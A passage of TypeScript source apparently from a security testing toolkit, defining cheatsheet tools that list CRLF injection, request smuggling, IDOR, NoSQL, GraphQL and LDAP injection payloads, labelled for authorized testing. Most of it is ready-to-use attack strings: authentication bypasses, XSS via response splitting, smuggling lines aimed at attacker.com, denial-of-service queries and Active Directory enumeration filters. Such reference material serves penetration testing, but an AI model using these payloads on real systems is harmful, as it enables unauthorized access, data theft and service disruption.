                    ]
                },
                'splitting': {
                    title: 'Response Splitting (XSS via CRLF)',
                    items: [
                        '%0d%0a%0d%0a<html><script>alert(1)</script></html>',
                        '%0d%0aContent-Type:text/html%0d%0a%0d%0a<script>alert(1)</script>',
                        '%0d%0aContent-Length:35%0d%0a%0d%0a<html>Injected</html>',
                        '%0d%0a%0d%0aHTTP/1.1 200 OK%0d%0aContent-Type:text/html%0d%0a%0d%0a<script>alert(document.domain)</script>',
                        '%0d%0a%0d%0a<img src=x onerror=alert(1)>',
                        '%0d%0aContent-Type:text/html%0d%0a%0d%0a<svg onload=alert(1)>',
                    ]
                },
                'encoded': {
                    title: 'Encoded Variations',
                    items: [
                        '%E5%98%8A%E5%98%8D (UTF-8 encoded)',
                        '%c0%8d%c0%8a (Overlong UTF-8)',
                        '%c0%8a%c0%8d (Overlong UTF-8 v2)',
                        '%%0d%%0a (Double URL encode)',
                        '%250d%250a (Double URL encode v2)',
                        '%25%30%64%25%30%61 (Triple encode)',
                        '%u000d%u000a (Unicode)',
                        '%u000d%u000a%u000d%u000a (Unicode x2)',
                        '%0d%0a (raw)',
                        '%0D%0A (uppercase)',
                        '\\x0d\\x0a (hex)',
                        '\\015\\012 (octal)',
                        '%ef%bc%8d%ef%bc%8a (fullwidth)',
                        '&#13;&#10; (HTML entity)',
                        '%0d%0a%20 (with space)',
                    ]
                },
                'smuggling': {
                    title: 'HTTP Request Smuggling via CRLF',
                    items: [
                        'GET / HTTP/1.1%0d%0aHost: attacker.com%0d%0a%0d%0aGET /admin HTTP/1.1',
                        'GET / HTTP/1.1%0d%0aHost: legit.com%0d%0aContent-Length:0%0d%0a%0d%0aGET /admin HTTP/1.1%0d%0aHost: legit.com',
                        'POST / HTTP/1.1%0d%0aHost: legit.com%0d%0aTransfer-Encoding:chunked%0d%0a%0d%0a0%0d%0a%0d%0aGET /admin HTTP/1.1',
                        'GET /%0d%0aHost: attacker.com HTTP/1.1',
                        'GET / HTTP/1.1%0d%0aHost: attacker.com%0d%0aX-Forwarded-Host: attacker.com',
                        'GET /?x=%0d%0aHost:attacker.com HTTP/1.1',
                    ]
                },
                'points': {
                    title: 'Injection Points',
                    items: [
                        'URL path and query string (?url=, ?redirect=, ?next=)',
                        'Host header and X-Forwarded-Host / X-Forwarded-For',
                        'Referer and Origin headers',
                        'User-Agent, Accept-Language, Cookie values',
                        'Set-Cookie name/value reflection',
                        'Redirect Location header construction',
                        'Filename in Content-Disposition',
                        'HTTP/2 pseudo-headers (:path, :authority)',
                        'WebSocket handshake headers',
                        'Proxy/CDN forwarded headers',
                        'Email headers (Subject, From, To)',
                        'Log lines rendered into admin panels',
                    ]
                },
                'impact': {
                    title: 'Impact / Exploitation',
                    items: [
                        'Response splitting → stored/reflected XSS',
                        'Session fixation via injected Set-Cookie',
                        'Cache poisoning (inject headers into cached response)',
                        'Open redirect via injected Location',
                        'CORS bypass via injected Access-Control-Allow-Origin',
                        'Request smuggling → auth bypass / desync',
                        'Security header removal (CSP, HSTS, X-Frame-Options)',
                        'Log injection / forged log entries',
                        'Email header injection → spam / spoofing',
                        'CRLF in SMTP → additional recipients / body injection',
                    ]
                },
                'http2': {
                    title: 'HTTP/2 & HTTP/3',
                    items: [
                        'HTTP/2 forbids CR/LF in header values — servers may reject or normalize.',
                        'H2.CL / H2.TE: inject Content-Length / Transfer-Encoding via pseudo-header confusion.',
                        'Header name injection: use :path with %0d%0a where proxies downgrade to HTTP/1.1.',
                        'HPACK / QPACK decoding differences between front-end and back-end.',
                        'HTTP/3 (QUIC) header validation varies by implementation.',
                        'Test downgrade paths: H2 → H1 reverse proxy → origin.',
                        'Try \\r\\n, %0d%0a, and Unicode line separators (U+2028, U+2029).',
                    ]
                }
            };

            const categoryLabels: Record<string, string> = {
                all: 'All Categories',
                basic: 'Basic Payloads',
                headers: 'Header Injection',
                splitting: 'Response Splitting',
                encoded: 'Encoded Variations',
                smuggling: 'Request Smuggling',
                points: 'Injection Points',
                impact: 'Impact / Exploitation',
                http2: 'HTTP/2 & HTTP/3',
            };

            const selected: CheatsheetSection[] = category === 'all'
                ? Object.values(sections)
                : (() => {
                    const section = sections[category as keyof typeof sections];
                    return section ? [section] : [];
                })();

            const note = [
                'Test Parameters',
                '• ?url=, ?redirect=, ?next=, ?return=',
                '• Host header, X-Forwarded-For, Referer',
                '• User-Agent, Cookie values',
                '• Any header that gets reflected',
            ].join('\n');

            return cheatsheetResult('CRLF Injection Cheatsheet', selected, {
                context: [{ label: 'Category', value: categoryLabels[category] ?? category }],
                note,
            });
        }, { label: 'CRLF Injection' }),
    },



    // =================IDOR CHEATSHEET=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'idor-cheatsheet',
        name: 'IDOR/Access Control Cheatsheet',
        description: 'IDOR and broken access control test patterns (for authorized testing)',
        category: 'security',
        recipeCompatible: false,
        keywords: ['idor', 'access', 'control', 'bac', 'authorization', 'id', 'uuid'],
        informational: true,
        inputs: [
            {
                name: 'category',
                type: 'select',
                label: 'Attack Category',
                defaultValue: 'all',
                options: [
                    { label: 'All Categories', value: 'all' },
                    { label: 'Numeric ID Manipulation', value: 'numeric' },
                    { label: 'Encoded/Hashed IDs', value: 'encoded' },
                    { label: 'Parameter Pollution', value: 'pollution' },
                    { label: 'HTTP Method Tampering', value: 'http' },
                    { label: 'Path Traversal IDs', value: 'path' },
                    { label: 'Header Bypasses', value: 'headers' },
                    { label: 'GraphQL IDOR', value: 'graphql' },
                    { label: 'Mass Assignment', value: 'mass' },
                    { label: 'Forced Browsing / Discovery', value: 'forced' },
                    { label: 'Object Types', value: 'objects' },
                    { label: 'Vulnerable Parameters', value: 'params' },
                    { label: 'Testing Checklist', value: 'checklist' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const category = S(inputs.category, 'all');

            const sections = {
                'numeric': {
                    title: 'Numeric ID Manipulation',
                    items: [
                        '/api/user/123 → /api/user/124 (increment)',
                        '/api/user/123 → /api/user/122 (decrement)',
                        '/api/user/123 → /api/user/1 (first user)',
                        '/api/user/123 → /api/user/0 (zero)',
                        '/api/user/123 → /api/user/-1 (negative)',
                        '/api/user/123 → /api/user/999999 (high number)',
                        '/api/user/123 → /api/user/00123 (zero-padded)',
                        '/api/user/123 → /api/user/123.0 (float)',
                        '/api/user/123 → /api/user/123.5 (float)',
                        '/api/user/123 → /api/user/123%00 (null byte)',
                        '/api/user/123 → /api/user/123%20 (trailing space)',
                        '/api/user/123 → /api/user/123/ (trailing slash)',
                        '/api/user/123 → /api/user/+123 (plus sign)',
                        '/api/user/123 → /api/user/0x7b (hex)',
                        '/api/user/123 → /api/user/0123 (octal-ish)',
                        '/api/user/123 → /api/user/1234567890123456789 (overflow)',
                        'Enumerate 1..N with ffuf/wfuzz/Intruder',
                    ]
                },
                'encoded': {
                    title: 'Encoded/Hashed ID Attacks',
                    items: [
                        'Base64: MTIz → decode to 123, change, re-encode',
                        'Base64 URL-safe: MTIz → decode, modify, re-encode',
                        'Hex: 0x7B → decode, modify, re-encode',
                        'MD5: Enumerate md5(1), md5(2), md5(3)...',
                        'SHA1: Enumerate sha1(1), sha1(2), sha1(3)...',
                        'UUID v1: Extract timestamp, generate nearby UUIDs',
                        'UUID v4: Check if it is actually random or predictable',
                        'JWT: Decode payload, modify user_id, re-sign',
                        'Encrypted IDs: Check for ECB mode patterns',
                        'Hashids: Brute-force salt / alphabet',
                        'Signed IDs: Check for HMAC bypass or algorithm confusion',
                    ]
                },
                'pollution': {
                    title: 'Parameter Pollution',
                    items: [
                        '?user_id=123&user_id=456 (duplicate param)',
                        '?user_id[]=123&user_id[]=456 (array)',
                        '?user_id=123,456 (comma separated)',
                        '?user_id=123|456 (pipe separated)',
                        'POST: user_id=123 + GET: ?user_id=456',
                        'JSON: {"user_id":123,"user_id":456}',
                        'JSON: {"user_id":123,"user_id":{"$ne":null}}',
                        'JSON: {"user_id":[123,456]}',
                        'Nested: {"user":{"id":123},"user":{"id":456}}',
                        'HPP: ?id=123&id[]=456&id=789',
                    ]
                },
                'http': {
                    title: 'HTTP Method Tampering',
                    items: [
                        'GET /admin → POST /admin',
                        'GET /admin → PUT /admin',
                        'GET /admin → DELETE /admin',
                        'GET /admin → PATCH /admin',
                        'GET /admin → HEAD /admin',
                        'GET /admin → OPTIONS /admin',
                        'X-HTTP-Method-Override: PUT',
                        'X-Method-Override: DELETE',
                        '_method=PUT (form parameter)',
                        '?_method=DELETE',
                        'Content-Type: application/x-www-form-urlencoded → application/json',
                    ]
                },
                'path': {
                    title: 'Path Traversal in IDs',
                    items: [
                        '/api/user/123/../456',
                        '/api/user/123%2f..%2f456',
                        '/api/user/123;id=456',
                        '/api/v1/user/123 → /api/v2/user/123',
                        '/api/user/123 → /api/admin/user/123',
                        '/api/user/123 → /api/user/123/admin',
                        '/api/user/123 → /api/user/123?admin=true',
                        '/api/user/123 → /api/user/123.json',
                        '/api/user/123 → /api/user/123.xml',
                        '/api/user/123 → /api/user/123%2ejson',
                    ]
                },
                'headers': {
                    title: 'Header-Based Bypasses',
                    items: [
                        'X-Original-URL: /admin',
                        'X-Rewrite-URL: /admin',
                        'X-Forwarded-For: 127.0.0.1',
                        'X-Forwarded-Host: 127.0.0.1',
                        'X-Forwarded-Prefix: /admin',
                        'X-Remote-IP: 127.0.0.1',
                        'X-Remote-Addr: 127.0.0.1',
                        'X-Client-IP: 127.0.0.1',
                        'X-Real-IP: 127.0.0.1',
                        'X-Originating-IP: 127.0.0.1',
                        'X-Host: 127.0.0.1',
                        'Referer: https://admin.target.com',
                        'Origin: https://admin.target.com',
                        'X-Requested-With: XMLHttpRequest',
                        'X-User-Id: 1',
                        'X-UserId: 1',
                    ]
                },
                'graphql': {
                    title: 'GraphQL IDOR',
                    items: [
                        'query { user(id: 123) { ... } } → id: 124',
                        'Introspection → find hidden queries',
                        'Batching: [{query1},{query2}]',
                        'Aliases: { a: user(id:1) b: user(id:2) }',
                        'Fragments: reuse fields across IDs',
                        'Mutation: mutation { updateUser(id:124, role:"admin"){...} }',
                        'Node interface: query { node(id:"..."){...} }',
                        'Check field-level authorization, not just query-level',
                    ]
                },
                'mass': {
                    title: 'Mass Assignment',
                    items: [
                        'Add: "role":"admin", "is_admin":true, "verified":true',
                        'Add: "account_id":1, "user_id":1, "owner_id":1',
                        'Add: "balance":999999, "credits":999999',
                        'Add: "email_verified":true, "status":"active"',
                        'Add: "permissions":["admin"], "groups":["admin"]',
                        'Add: "created_at":"1970-01-01", "updated_at":"1970-01-01"',
                        'Try nested objects: {"user":{"role":"admin"}}',
                        'Try arrays: {"roles":["admin","user"]}',
                        'Check PUT/PATCH vs POST — different binders',
                        'Check framework-specific params: _method, __proto__, constructor',
                        'Look for hidden fields in HTML forms and API docs',
                    ]
                },
                'forced': {
                    title: 'Forced Browsing / Discovery',
                    items: [
                        '/admin, /administrator, /admin.php, /admin/',
                        '/api/admin, /api/v1/admin, /internal, /private',
                        '/backup, /backups, /.git/, /.env, /.svn/',
                        '/debug, /actuator, /actuator/env, /swagger-ui.html',
                        '/console, /phpmyadmin, /server-status, /server-info',
                        '/robots.txt, /sitemap.xml, /crossdomain.xml',
                        '/.well-known/security.txt',
                        'Try HTTP verbs and case variations: /Admin, /ADMIN',
                        'Try path normalization: //admin, /./admin, /admin/.',
                        'Try extension changes: /admin.json, /admin.xml, /admin.html',
                    ]
                },
                'objects': {
                    title: 'Object Types to Test',
                    items: [
                        'Users / accounts / profiles',
                        'Orders / invoices / receipts / payments',
                        'Documents / files / attachments / uploads',
                        'Messages / comments / notifications',
                        'Teams / organizations / workspaces',
                        'API keys / tokens / sessions',
                        'Support tickets / reports',
                        'Addresses / payment methods',
                        'Courses / lessons / enrollments',
                        'Shopping carts / wishlists',
                    ]
                },
                'params': {
                    title: 'Common Vulnerable Params',
                    items: [
                        'id, user_id, account_id, doc_id, order_id',
                        'file, filename, path, report, invoice',
                        'email, username, uid, guid, pid',
                        'org_id, tenant_id, workspace_id, team_id',
                        'project_id, task_id, ticket_id, case_id',
                        'message_id, comment_id, post_id',
                        'key, token, session, api_key',
                        'ref, referrer, owner, parent_id',
                    ]
                },
                'checklist': {
                    title: 'Testing Checklist',
                    items: [
                        'Map every object reference (IDs, UUIDs, filenames) in requests.',
                        'Create two accounts and swap identifiers between them.',
                        'Test horizontal (same role) and vertical (lower→higher role) access.',
                        'Check read, update, delete — not just read.',
                        'Test both API and UI paths; UI may hide what the API allows.',
                        'Try removed/disabled accounts and expired sessions.',
                        'Check GraphQL, REST, and batch/bulk endpoints.',
                        'Verify server-side authorization, not client-side hiding.',
                        'Look for predictable IDs (sequential, timestamp-based).',
                        'Test with different Content-Types and HTTP methods.',
                    ]
                }
            };

            const categoryLabels: Record<string, string> = {
                all: 'All Categories',
                numeric: 'Numeric ID Manipulation',
                encoded: 'Encoded/Hashed IDs',
                pollution: 'Parameter Pollution',
                http: 'HTTP Method Tampering',
                path: 'Path Traversal IDs',
                headers: 'Header Bypasses',
                graphql: 'GraphQL IDOR',
                mass: 'Mass Assignment',
                forced: 'Forced Browsing / Discovery',
                objects: 'Object Types',
                params: 'Vulnerable Parameters',
                checklist: 'Testing Checklist',
            };

            const selected: CheatsheetSection[] = category === 'all'
                ? Object.values(sections)
                : (() => {
                    const section = sections[category as keyof typeof sections];
                    return section ? [section] : [];
                })();

            return cheatsheetResult('IDOR/Broken Access Control Cheatsheet', selected, {
                context: [{ label: 'Category', value: categoryLabels[category] ?? category }],
            });
        }, { label: 'IDOR Cheatsheet' }),
    },

    // =================NOSQL INJECTION=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'nosql-injection-cheatsheet',
        name: 'NoSQL Injection Cheatsheet',
        description: 'NoSQL injection payloads for MongoDB, CouchDB, Redis, Cassandra and Elasticsearch (for authorized testing)',
        category: 'security',
        keywords: ['nosql', 'mongodb', 'couchdb', 'redis', 'cassandra', 'elasticsearch', 'injection', 'payload'],
        informational: true,
        recipeCompatible: false,
        inputs: [
            {
                name: 'dbType',
                type: 'select',
                label: 'Database',
                defaultValue: 'generic',
                options: [
                    { label: 'Generic / Unknown', value: 'generic' },
                    { label: 'MongoDB', value: 'mongodb' },
                    { label: 'CouchDB', value: 'couchdb' },
                    { label: 'Redis', value: 'redis' },
                    { label: 'Cassandra', value: 'cassandra' },
                    { label: 'Elasticsearch', value: 'elasticsearch' },
                ],
            },
            {
                name: 'category',
                type: 'select',
                label: 'Payload Category',
                defaultValue: 'all',
                options: [
                    { label: 'All Categories', value: 'all' },
                    { label: 'Authentication Bypass', value: 'auth' },
                    { label: 'Operator Injection', value: 'operator' },
                    { label: 'JavaScript Injection', value: 'javascript' },
                    { label: 'Blind / Boolean', value: 'blind' },
                    { label: 'Enumeration', value: 'enum' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const dbType = S(inputs.dbType, 'generic');
            const category = S(inputs.category, 'all');

            const payloads: Record<string, Record<string, string[]>> = {
                auth: {
                    generic: [
                        `{"username":{"$ne":null},"password":{"$ne":null}}`,
                        `{"username":{"$gt":""},"password":{"$gt":""}}`,
                        `{"username":{"$regex":".*"},"password":{"$regex":".*"}}`,
                        `username[$ne]=x&password[$ne]=x`,
                        `username[$gt]=&password[$gt]=`,
                        `username[$regex]=.*&password[$regex]=.*`,
                        `{"$or":[{"username":"admin"},{"password":{"$ne":"x"}}]}`,
                        `' || '1'=='1`,
                        `' || 1==1//`,
                        `{"username":"admin","password":{"$ne":"wrong"}}`,
                        `{"username":{"$in":["admin","root"]},"password":{"$ne":null}}`,
                    ],
                    mongodb: [
                        `{"username":{"$ne":null},"password":{"$ne":null}}`,
                        `{"username":{"$gt":""},"password":{"$gt":""}}`,
                        `{"username":{"$regex":"^admin"},"password":{"$ne":"x"}}`,
                        `username[$ne]=x&password[$ne]=x`,
                        `username[$gt]=&password[$gt]=`,
                        `{"$or":[{"username":"admin"},{"username":{"$ne":null}}]}`,
                        `{"username":"admin","password":{"$ne":"x"}}`,
                    ],
                    couchdb: [
                        `{"$or":[{"_id":{"$gt":null}}]}`,
                        `{"selector":{"_id":{"$gt":null}}}`,
                        `{"selector":{"$or":[{"name":"admin"}]}}`,
                    ],
                    redis: [`*`, `KEYS *`, `CONFIG GET *`, `INFO`],
                    cassandra: [`SELECT * FROM system_schema.keyspaces`, `SELECT * FROM system_auth.roles`],
                    elasticsearch: [
                        `{"query":{"bool":{"must":[{"match_all":{}}]}}}`,
                        `_search?q=*`,
                        `{"query":{"exists":{"field":"password"}}}`,
                    ],
                },
                operator: {
                    generic: [
                        `{"$where":"return true"}`,
                        `{"$where":"this.username == 'admin'"}`,
                        `{"$where":"function(){return true}"}`,
                        `{"username":{"$regex":"^a"}}`,
                        `{"username":{"$exists":true}}`,
                        `{"username":{"$type":"string"}}`,
                        `{"username":{"$nin":[]}}`,
                        `{"$nor":[{"username":"x"}]}`,
                        `{"$expr":{"$gt":["$password",""]}}`,
                        `{"$comment":"x"}`,
                    ],
                    mongodb: [
                        `{"$where":"sleep(5000)"}`,
                        `{"$where":"this.password.match(/^a/)"}`,
                        `{"$expr":{"$gt":["$password",""]}}`,
                        `{"$function":{"body":"function(){return true}","args":[],"lang":"js"}}`,
                        `{"username":{"$regex":"^a","$options":"i"}}`,
                        `{"$jsonSchema":{"required":["password"]}}`,
                    ],
                    couchdb: [
                        `{"selector":{"$or":[{"_id":{"$gt":null}}]}}`,
                        `{"selector":{"$not":{"_id":"x"}}}`,
                        `{"selector":{"_id":{"$regex":"^_"}}}`,
                    ],
                    redis: [`EVAL "return redis.call('keys','*')" 0`, `EVAL "return redis.call('get','x')" 0`],
                    cassandra: [`SELECT * FROM system_schema.tables`, `SELECT * FROM system_schema.columns`],
                    elasticsearch: [`{"script":{"source":"doc['x'].value"}}`, `{"query":{"script":{"script":"true"}}}`],
                },
                javascript: {
                    generic: [
                        `'; return true; var x='`,
                        `' || 1==1//`,
                        `'; sleep(5000); var x='`,
                        `'; while(true){} var x='`,
                        `'%3Breturn%20true%3Bvar%20x='`,
                    ],
                    mongodb: [
                        `'; return true; var x='`,
                        `'; return this.username == 'admin'; var x='`,
                        `' || 1==1//`,
                        `'; sleep(5000); var x='`,
                        `{"$where":"this.password.match(/^a/) && sleep(5000)"}`,
                        `{"$where":"while(true){}"}`,
                    ],
                },
                blind: {
                    generic: [
                        `{"username":{"$regex":"^a"}}`,
                        `{"username":{"$regex":"^admin"}}`,
                        `username[$regex]=^a&password[$ne]=x`,
                        `' || substring(this.password,1,1)=='a' || '`,
                        `' || this.password.length>0 || '`,
                    ],
                    mongodb: [
                        `{"username":{"$regex":"^a"}}`,
                        `{"$where":"this.username.match(/^a/)"}`,
                        `{"$where":"this.password.length>0"}`,
                        `{"$where":"this.password.match(/^a/) && sleep(5000)"}`,
                    ],
                    couchdb: [`{"selector":{"_id":{"$regex":"^a"}}}`, `{"selector":{"name":{"$regex":"^a"}}}`],
                    redis: [`EXISTS key`, `STRLEN key`],
                    cassandra: [`SELECT * FROM users WHERE username='a' ALLOW FILTERING`],
                    elasticsearch: [`{"query":{"wildcard":{"username":"a*"}}}`],
                },
                enum: {
                    generic: [
                        `{"$where":"Object.keys(this).join(',')"}`,
                        `{"$where":"this"}`,
                        `{"$where":"JSON.stringify(this)"}`,
                        `{"$where":"db.getCollectionNames()"}`,
                    ],
                    mongodb: [
                        `{"$where":"db.getCollectionNames()"}`,
                        `{"$where":"db.users.find().toArray()"}`,
                        `{"$where":"Object.keys(this).join(',')"}`,
                        `{"$where":"this.password"}`,
                    ],
                    couchdb: [`_all_docs?include_docs=true`, `_users/_all_docs`, `_config`, `_session`],
                    redis: [`KEYS *`, `CONFIG GET *`, `INFO`, `CLIENT LIST`, `COMMAND`],
                    cassandra: [
                        `SELECT * FROM system_schema.keyspaces`,
                        `SELECT * FROM system_schema.tables`,
                        `SELECT * FROM system_auth.roles`,
                        `SELECT * FROM system_auth.role_members`,
                    ],
                    elasticsearch: [`_cat/indices`, `_nodes`, `_cluster/health`, `_search?q=*`],
                },
            };

            const dbLabels: Record<string, string> = {
                generic: 'Generic / Unknown',
                mongodb: 'MongoDB',
                couchdb: 'CouchDB',
                redis: 'Redis',
                cassandra: 'Cassandra',
                elasticsearch: 'Elasticsearch',
            };
            const categoryLabels: Record<string, string> = {
                auth: 'Authentication Bypass',
                operator: 'Operator Injection',
                javascript: 'JavaScript Injection',
                blind: 'Blind / Boolean',
                enum: 'Enumeration',
            };

            const sections: CheatsheetSection[] = [];
            const categories = category === 'all' ? Object.keys(payloads) : [category];
            for (const cat of categories) {
                const group = payloads[cat];
                if (!group) continue;
                const generic = group.generic ?? [];
                const specific = dbType !== 'generic' ? (group[dbType] ?? []) : [];
                if (generic.length > 0) {
                    sections.push({ title: `${categoryLabels[cat] ?? cat} — Generic`, items: generic });
                }
                if (specific.length > 0) {
                    sections.push({ title: `${categoryLabels[cat] ?? cat} — ${dbLabels[dbType] ?? dbType}`, items: specific });
                }
            }

            return cheatsheetResult('NoSQL Injection Cheatsheet', sections, {
                context: [
                    { label: 'Database', value: dbLabels[dbType] ?? dbType },
                    { label: 'Category', value: category === 'all' ? 'All Categories' : (categoryLabels[category] ?? category) },
                ],
            });
        }, { label: 'NoSQL Injection' }),
    },

    // =================GRAPHQL SECURITY=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'graphql-security-cheatsheet',
        name: 'GraphQL Security Cheatsheet',
        description: 'GraphQL introspection, enumeration, authorization, injection, batching and CSRF payloads (for authorized testing)',
        category: 'security',
        keywords: ['graphql', 'api', 'introspection', 'batching', 'idor', 'injection', 'payload'],
        informational: true,
        recipeCompatible: false,
        inputs: [
            {
                name: 'category',
                type: 'select',
                label: 'Category',
                defaultValue: 'all',
                options: [
                    { label: 'All Categories', value: 'all' },
                    { label: 'Introspection', value: 'introspection' },
                    { label: 'Schema Enumeration', value: 'enumeration' },
                    { label: 'Authorization / IDOR', value: 'auth' },
                    { label: 'Injection', value: 'injection' },
                    { label: 'Batching / DoS', value: 'batching' },
                    { label: 'CSRF / Transport', value: 'csrf' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const category = S(inputs.category, 'all');

            const sections: Record<string, CheatsheetSection> = {
                introspection: {
                    title: 'Introspection',
                    items: [
                        `{__schema{types{name kind}}}`,
                        `{__schema{queryType{name} mutationType{name} subscriptionType{name}}}`,
                        `{__type(name:"User"){name fields{name type{name kind ofType{name}}}}}`,
                        `query IntrospectionQuery{__schema{queryType{name} mutationType{name} types{...FullType}}} fragment FullType on __Type{kind name fields(includeDeprecated:true){name args{name type{name kind ofType{name}}} type{name kind ofType{name}}} inputFields{name type{name kind}} interfaces{name} enumValues{name} possibleTypes{name}}`,
                        `{__schema{directives{name locations args{name}}}}`,
                        `{__typename}`,
                        `{__schema{types{name fields{name}}}}`,
                        `{__schema{mutationType{name}}}`,
                    ],
                },
                enumeration: {
                    title: 'Schema Enumeration',
                    items: [
                        `{__schema{types{name kind fields{name args{name type{name}}}}}}`,
                        `query{__type(name:"Query"){fields{name args{name}}}}`,
                        `query{__type(name:"Mutation"){fields{name}}}`,
                        `query{user(id:1){id email role}}`,
                        `query{users{id email role}}`,
                        `query{viewer{id email}}`,
                        `{__schema{types{name kind description}}}`,
                        `query{usr{id}}`,
                        `query{__type(name:"SecretType"){name fields{name}}}`,
                    ],
                },
                auth: {
                    title: 'Authorization / IDOR',
                    items: [
                        `{a:user(id:1){email} b:user(id:2){email}}`,
                        `mutation{updateUser(id:2,role:"admin"){id role}}`,
                        `mutation{deleteUser(id:2){id}}`,
                        `mutation{updateUser(input:{id:2,role:"admin"}){id role}}`,
                        `query{node(id:"..."){... on User{email role}}}`,
                        `query{user(id:2){... on Admin{secret}}}`,
                        `mutation{createUser(input:{email:"x",role:"admin"}){id}}`,
                        `query{users(first:1000){id email role}}`,
                        `mutation{updateUser(id:2,isAdmin:true){id isAdmin}}`,
                    ],
                },
                injection: {
                    title: 'Injection',
                    items: [
                        `query{user(id:"1 OR 1=1"){id}}`,
                        `query{user(id:"1'"){id}}`,
                        `query{search(q:"' OR 1=1--"){id}}`,
                        `query{user(id:"1\\"){id}}`,
                        `query{user(id:"{\\"$ne\\":null}"){id}}`,
                        `query{user(id:"1; WAITFOR DELAY '0:0:5'"){id}}`,
                        `query{user(id:"1 UNION SELECT password FROM users"){id}}`,
                        'query{user(id:"${7*7}"){id}}',
                        `query{search(q:"<script>alert(1)</script>"){id}}`,
                        `{"query":"query($id:ID!){user(id:$id){id}}","variables":{"id":"1 OR 1=1"}}`,
                    ],
                },
                batching: {
                    title: 'Batching / DoS',
                    items: [
                        `[{"query":"{__typename}"},{"query":"{__typename}"}]`,
                        `[{"query":"mutation{login(user:\\"a\\",pass:\\"1\\"){token}}"},{"query":"mutation{login(user:\\"a\\",pass:\\"2\\"){token}}"}]`,
                        `{a:__typename b:__typename c:__typename d:__typename e:__typename}`,
                        `query{user(id:1){friends{friends{friends{friends{id}}}}}}`,
                        `fragment F on User{...F} query{user{...F}}`,
                        `query{__schema{types{fields{type{ofType{ofType{ofType{name}}}}}}}}`,
                        `query{search(q:"*"){id}}`,
                        `query{users(first:999999){id}}`,
                    ],
                },
                csrf: {
                    title: 'CSRF / Transport',
                    items: [
                        `GET /graphql?query={__typename}`,
                        `POST /graphql Content-Type: application/x-www-form-urlencoded — query={__typename}`,
                        `POST /graphql Content-Type: application/graphql — raw query body`,
                        `POST /graphql Content-Type: text/plain (simple request, no preflight)`,
                        `form action="/graphql" method="POST" with query=mutation{...}`,
                        `GET /graphql?query=mutation{updateUser(id:2,role:"admin"){id}}`,
                        `Missing CSRF token / Origin not validated`,
                        `WebSocket subscription without origin check`,
                        `CORS Access-Control-Allow-Origin: * with credentials`,
                    ],
                },
            };

            const categoryLabels: Record<string, string> = {
                all: 'All Categories',
                introspection: 'Introspection',
                enumeration: 'Schema Enumeration',
                auth: 'Authorization / IDOR',
                injection: 'Injection',
                batching: 'Batching / DoS',
                csrf: 'CSRF / Transport',
            };

            const selected: CheatsheetSection[] = category === 'all'
                ? Object.values(sections)
                : [sections[category]].filter((section): section is CheatsheetSection => Boolean(section));

            return cheatsheetResult('GraphQL Security Cheatsheet', selected, {
                context: [{ label: 'Category', value: categoryLabels[category] ?? category }],
            });
        }, { label: 'GraphQL Security' }),
    },

    // =================LDAP INJECTION=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'ldap-injection-cheatsheet',
        name: 'LDAP Injection Cheatsheet',
        description: 'LDAP and Active Directory injection payloads (for authorized testing)',
        category: 'security',
        keywords: ['ldap', 'active', 'directory', 'injection', 'ad', 'filter', 'payload'],
        informational: true,
        recipeCompatible: false,
        inputs: [
            {
                name: 'category',
                type: 'select',
                label: 'Category',
                defaultValue: 'all',
                options: [
                    { label: 'All Categories', value: 'all' },
                    { label: 'Authentication Bypass', value: 'auth' },
                    { label: 'Filter Injection', value: 'filter' },
                    { label: 'Blind / Boolean', value: 'blind' },
                    { label: 'Active Directory', value: 'ad' },
                    { label: 'Encoding', value: 'encoding' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const category = S(inputs.category, 'all');

            const sections: Record<string, CheatsheetSection> = {
                auth: {
                    title: 'Authentication Bypass',
                    items: [
                        `*`,
                        `*)(uid=*))(|(uid=*`,
                        `admin*`,
                        `*)(cn=*`,
                        `*)(objectClass=*`,
                        `*)(|(password=*))`,
                        `*))%00`,
                        `*)(uid=*)(userPassword=*`,
                        `admin)(&(password=*))`,
                        `)(|(uid=*`,
                        `*)(sAMAccountName=*`,
                    ],
                },
                filter: {
                    title: 'Filter Injection',
                    items: [
                        `*)(cn=*`,
                        `admin)(&(password=*))`,
                        `*)(|(cn=*)(sn=*))`,
                        `*)(mail=*@*`,
                        `*)(objectClass=*`,
                        `*)(&(objectClass=user)(cn=*`,
                        `)(|(userPassword=*))`,
                        `*)(description=*`,
                        `*)(memberOf=*`,
                        `*)(userPrincipalName=*`,
                    ],
                },
                blind: {
                    title: 'Blind / Boolean',
                    items: [
                        `*)(cn=a*`,
                        `*)(cn=b*`,
                        `*)(cn=admin)(|(password=a*`,
                        `admin)(&(password=a*))`,
                        `*)(&(objectClass=user)(sAMAccountName=a*`,
                        `*)(&(userPassword=a*`,
                        `*)(&(cn=admin)(userPassword=a*`,
                    ],
                },
                ad: {
                    title: 'Active Directory',
                    items: [
                        `(&(objectCategory=person)(objectClass=user))`,
                        `(&(objectCategory=person)(objectClass=user)(adminCount=1))`,
                        `(userAccountControl:1.2.840.113556.1.4.803:=512)`,
                        `(userAccountControl:1.2.840.113556.1.4.803:=2)`,
                        `(ms-Mcs-AdmPwd=*)`,
                        `(servicePrincipalName=*)`,
                        `(memberOf=CN=Domain Admins,CN=Users,DC=corp,DC=local)`,
                        `(&(objectClass=user)(!(userAccountControl:1.2.840.113556.1.4.803:=2)))`,
                        `(msDS-AllowedToDelegateTo=*)`,
                        `(userPassword=*)`,
                    ],
                },
                encoding: {
                    title: 'Encoding',
                    items: [
                        `\\2a  (*)`,
                        `\\28  (()`,
                        `\\29  ())`,
                        `\\5c  (\\)`,
                        `\\00  (NUL)`,
                        `%2a`,
                        `%28`,
                        `%29`,
                        `%00`,
                        `*))%00`,
                        `\\2a\\29\\28`,
                    ],
                },
            };

            const categoryLabels: Record<string, string> = {
                all: 'All Categories',
                auth: 'Authentication Bypass',
                filter: 'Filter Injection',
                blind: 'Blind / Boolean',
                ad: 'Active Directory',
                encoding: 'Encoding',
            };

            const selected: CheatsheetSection[] = category === 'all'
                ? Object.values(sections)
                : [sections[category]].filter((section): section is CheatsheetSection => Boolean(section));

            return cheatsheetResult('LDAP Injection Cheatsheet', selected, {
